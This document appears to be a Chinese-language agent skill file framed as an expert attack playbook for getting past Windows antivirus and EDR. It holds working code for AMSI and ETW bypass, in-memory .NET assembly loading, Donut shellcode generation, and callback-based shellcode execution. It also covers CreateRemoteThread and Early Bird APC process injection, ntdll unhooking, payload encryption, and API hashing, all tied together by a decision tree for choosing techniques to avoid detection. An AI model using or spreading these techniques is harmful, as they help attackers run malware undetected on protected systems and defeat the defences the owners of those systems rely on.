---
name: windows-av-evasion
description: >-
  Windows AV/EDR 规避——绕过 AMSI、ETW 等时用。
category: system
layer: technique
tags: [technique, system, windows, evasion]
---

# 技能：AV/EDR 绕过 —— 专家攻击剧本

> **加载判据**：Windows 平台 AV/EDR 绕过专家技术。

## 1. AMSI 绕过概述

AMSI（反恶意软件扫描接口）在运行时检查 PowerShell、.NET、VBScript、JScript 和 Office 宏。

### 关键 AMSI 绕过类别

| 类别 | 方法 | 检测风险 | 持久性 |
|---|---|---|---|
| 内存打补丁 | 在 `amsi.dll` 中打补丁 `AmsiScanBuffer` | 中 | 每进程 |
| 反射 | 通过 .NET 反射修改 AMSI 初始化标志 | 中 | 每会话 |
| 字符串混淆 | 编码/拆分 AMSI 触发字符串 | 低 | 每 payload |
| PowerShell 降级 | 强制使用 PS v2（无 AMSI） | 低 | 每会话 |
| CLM 绕过 | 逃逸受限语言模式 | 中 | 每会话 |
| COM 劫持 | 重定向 AMSI COM 服务器 | 低 | 每用户 |

### 快速 AMSI 绕过（单行命令）

```powershell
# PowerShell v2 降级（若 .NET 2.0 可用 —— v2 中没有 AMSI）
powershell -Version 2

# 基于反射（设置 amsiInitFailed = true）
# 经过混淆以规避静态检测 —— 完整模式见 AMSI_BYPASS_TECHNIQUES.md
```## 2. ETW 绕过

ETW（Windows 事件跟踪）向 EDR 提供遥测数据。打补丁 `EtwEventWrite` 可阻止 .NET 程序集加载事件。

### 打补丁 EtwEventWrite

```csharp
// C# —— 打补丁 EtwEventWrite 使其立即返回
var ntdll = GetModuleHandle("ntdll.dll");
var etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
// 写入：ret (0xC3) 到首字节
VirtualProtect(etwAddr, 1, 0x40, out uint oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, 1, oldProtect, out _);
```

### PowerShell ETW 绕过

```powershell
# 禁用脚本块日志（ETW provider）
[Reflection.Assembly]::LoadWithPartialName('System.Management.Automation')
# 设置内部字段以禁用 ETW 跟踪
```## 3. .NET 程序集加载

### 内存中 Assembly.Load

```csharp
byte[] assemblyBytes = File.ReadAllBytes("tool.exe");
// 或从 URL 下载、从资源解密
Assembly assembly = Assembly.Load(assemblyBytes);
assembly.EntryPoint.Invoke(null, new object[] { args });
```

### Donut —— 将 .NET 程序集转换为 shellcode

```bash
# 从 .NET EXE 生成 shellcode
donut -f tool.exe -o payload.bin -a 2 -c ToolNamespace.Program -m Main

# 带参数
donut -f Rubeus.exe -o rubeus.bin -a 2 -p "kerberoast /outfile:tgs.txt"

# 然后通过任意注入技术加载 shellcode（§5）
```

### execute-assembly（C2 框架）

```
# Cobalt Strike
execute-assembly /path/to/Rubeus.exe kerberoast

# Sliver
execute-assembly /path/to/SharpHound.exe -c all

# Havoc
dotnet inline-execute /path/to/tool.exe args
```## 4. Shellcode 执行技术

### VirtualAlloc + 回调（避免 CreateThread）

```csharp
IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
Marshal.Copy(sc, 0, addr, sc.Length);
// 使用回调 API 代替 CreateThread（受监控较少）
EnumWindows(addr, IntPtr.Zero);
```

**用于 shellcode 执行的回调 API**：`EnumWindows`、`EnumChildWindows`、`EnumFonts`、`EnumDesktops`、`CertEnumSystemStore`、`EnumDateFormats` —— 都接受可指向 shellcode 的函数指针。
## 5. 进程注入技术

| 技术 | 使用的 API | 检测风险 | 备注 |
|---|---|---|---|
| **CreateRemoteThread** | OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread | 高 | 经典，受重点监控 |
| **NtMapViewOfSection** | NtCreateSection, NtMapViewOfSection | 中 | 共享内存，较少见 |
| **Process Hollowing** | CreateProcess (SUSPENDED), NtUnmapViewOfSection, WriteProcessMemory, ResumeThread | 中 | 替换进程映像 |
| **Thread Hijacking** | SuspendThread, SetThreadContext, ResumeThread | 中 | 修改现有线程 |
| **Early Bird** | CreateProcess (SUSPENDED), QueueUserAPC, ResumeThread | 低-中 | 在主线程之前执行 APC |
| **Phantom DLL Hollowing** | 映射 DLL section，用 shellcode 覆盖 | 低 | 利用合法的 DLL 映射 |
| **Module Stomping** | LoadLibrary，覆盖 `.text` 节 | 低 | 由合法 DLL 支撑 |
| **Transacted Hollowing** | NtCreateTransaction, NtCreateSection | 低 | 无可疑内存分配 |

### CreateRemoteThread（基本模式）

```csharp
IntPtr hProcess = OpenProcess(0x001F0FFF, false, targetPid);
IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
WriteProcessMemory(hProcess, addr, sc, (uint)sc.Length, out _);
CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
```

### Early Bird APC 注入

```csharp
// 创建挂起的进程
STARTUPINFO si = new STARTUPINFO();
PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
CreateProcess(null, "C:\\Windows\\System32\\svchost.exe", ..., CREATE_SUSPENDED, ..., ref si, ref pi);

// 分配并写入 shellcode
IntPtr addr = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
WriteProcessMemory(pi.hProcess, addr, sc, (uint)sc.Length, out _);

// 向主线程排队 APC（在主入口点之前运行）
QueueUserAPC(addr, pi.hThread, IntPtr.Zero);
ResumeThread(pi.hThread);
```## 6. 解除 Hook —— 绕过 EDR API Hook

### 直接系统调用（SysWhispers / HellsGate）

EDR 会对 `ntdll.dll` 函数下 hook。直接系统调用通过直接调用内核来绕过 hook。

```
常规：用户代码 → ntdll.dll（已被 hook）→ 内核
直接：用户代码 → syscall 指令 → 内核（绕过 hook）
```

| 工具 | 方法 | 备注 |
|---|---|---|
| **SysWhispers2/3** | 编译时 syscall stub | 静态 syscall 号 |
| **HellsGate** | 运行时解析 syscall 号 | 动态，更难检测 |
| **HalosGate** | 从邻近未 hook 的 syscall 解析 | 处理部分 hook |
| **TartarusGate** | HalosGate 扩展 | 更健壮的解析 |

### 全新的 ntdll 副本

```csharp
// 从磁盘读取干净的 ntdll.dll
byte[] cleanNtdll = File.ReadAllBytes(@"C:\Windows\System32\ntdll.dll");
// 或从 KnownDlls：\KnownDlls\ntdll.dll
// 或从挂起的进程（创建牺牲进程，读取其 ntdll）

// 用干净副本覆盖被 hook 的 .text 节
// → ntdll 中所有 EDR hook 都被移除
```

### 间接系统调用

```
// 而非：syscall（在你的代码中 —— 可疑）
// 改为：跳转到 ntdll.dll 内部的 syscall 指令（合法位置）
// 栈上的 ret 地址指向 ntdll.dll，而不是你的代码
```## 7. Payload 加密与混淆

### 加密方法

```csharp
// AES 加密（首选）
using Aes aes = Aes.Create();
aes.Key = key; aes.IV = iv;
byte[] encrypted = aes.CreateEncryptor().TransformFinalBlock(shellcode, 0, shellcode.Length);

// XOR（简单、快速）
for (int i = 0; i < shellcode.Length; i++)
    shellcode[i] ^= key[i % key.Length];

// RC4（流密码，实现简单）
```

### Sleep 混淆

在 sleep 期间加密内存中的 shellcode，规避内存扫描器。

| 技术 | 方法 |
|---|---|
| **Ekko** | ROP 链 → sleep 期间加密堆/栈 |
| **Foliage** | 基于 APC 的 sleep 配合内存加密 |
| **DeathSleep** | sleep 期间取消线程注册 |

### 分阶段加载

```
阶段 1：小型加密加载器（规避静态分析）
阶段 2：运行时下载真正的 payload（加密）
阶段 3：在内存中解密 → 执行
```## 8. 特征码规避

### 字符串加密

```csharp
// 避免明文 API 名称、URL、工具名称
// 使用加密字符串，在运行时解密
string decrypted = Decrypt(encryptedApiName);
IntPtr funcPtr = GetProcAddress(GetModuleHandle("kernel32.dll"), decrypted);
```

### API 哈希

```csharp
// 通过哈希而非名称解析 API（规避字符串检测）
// 对 "VirtualAlloc" 哈希 → 0x91AFCA54
IntPtr func = GetProcAddressByHash(module, 0x91AFCA54);
```

### 元数据移除

```bash
# 去除 .NET 元数据
ConfuserEx / .NET Reactor / Obfuscar

# 移除 PE 元数据（时间戳、rich header、调试信息）
# 修改编译时间戳
# 去除 PDB 路径
```

### C2 框架规避

| 框架 | 关键规避特性 |
|---|---|
| **Cobalt Strike** | Malleable C2 profile、HTTP/S 流量整形、sleep jitter、PE 规避 |
| **Sliver** | 多种协议（mTLS、WireGuard、DNS）、无 stager、内置混淆 |
| **Havoc** | 间接系统调用、sleep 混淆、module stomping |
| **Brute Ratel** | Badger agent、syscall 规避、内置 ETW/AMSI 绕过 |
## 9. AV/EDR 绕过决策树

```
需要在受保护主机上执行工具/payload
│
├── 基于 PowerShell 的 payload？
│   ├── AMSI 阻断？ → 先绕过 AMSI（§1）
│   │   ├── .NET 2.0 可用？ → PS v2 降级（无 AMSI）
│   │   ├── 内存打补丁 AmsiScanBuffer
│   │   └── 基于反射的绕过
│   ├── 脚本块日志？ → ETW 绕过（§2）
│   └── 受限语言模式？ → CLM 绕过或改用 C#
│
├── .NET 程序集（Rubeus、SharpHound 等）？
│   ├── 直接执行被阻断？
│   │   ├── 内存中 Assembly.Load（§3）
│   │   ├── 用 Donut 转换为 shellcode（§3）
│   │   └── 使用 C2 execute-assembly（§3）
│   └── 仍被检测？
│       ├── 混淆程序集（ConfuserEx）
│       ├── 修改源码并重新编译
│       └── 若使用 CS 则用 BOF（Beacon Object Files）
│
├── 需要执行 shellcode？
│   ├── 基础 → VirtualAlloc + 回调（§4）
│   ├── 需要注入 → 按 OPSEC 选择技术（§5）
│   │   ├── 需要低检测 → module stomping 或 phantom DLL
│   │   ├── 中等 → early bird APC 或 NtMapViewOfSection
│   │   └── 快速粗暴 → CreateRemoteThread
│   └── 内存扫描器检测到 payload？
│       ├── 加密 payload → 仅在执行时解密（§7）
│       └── sleep 混淆（Ekko/Foliage）（§7）
│
├── EDR 对 ntdll.dll 下 hook？
│   ├── 直接系统调用（SysWhispers3/HellsGate）（§6）
│   ├── 从磁盘/KnownDlls 获取全新 ntdll 副本（§6）
│   └── 间接系统调用（返回到 ntdll 指令）（§6）
│
├── 特征码检测？
│   ├── 已知工具特征码 → 修改并重新编译
│   ├── 基于字符串 → 字符串加密 / API 哈希（§8）
│   ├── PE 元数据 → 去除/修改（§8）
│   └── 行为检测 → 改变执行流程，添加垃圾代码
│
└── 所有本地规避都失败？
    ├── 使用白利用（Living-off-the-Land，LOLBins）：certutil、mshta、regsvr32
    ├── 使用合法管理工具（PsExec、WMI、WinRM）
    └── 切换到无文件/纯内存技术
```
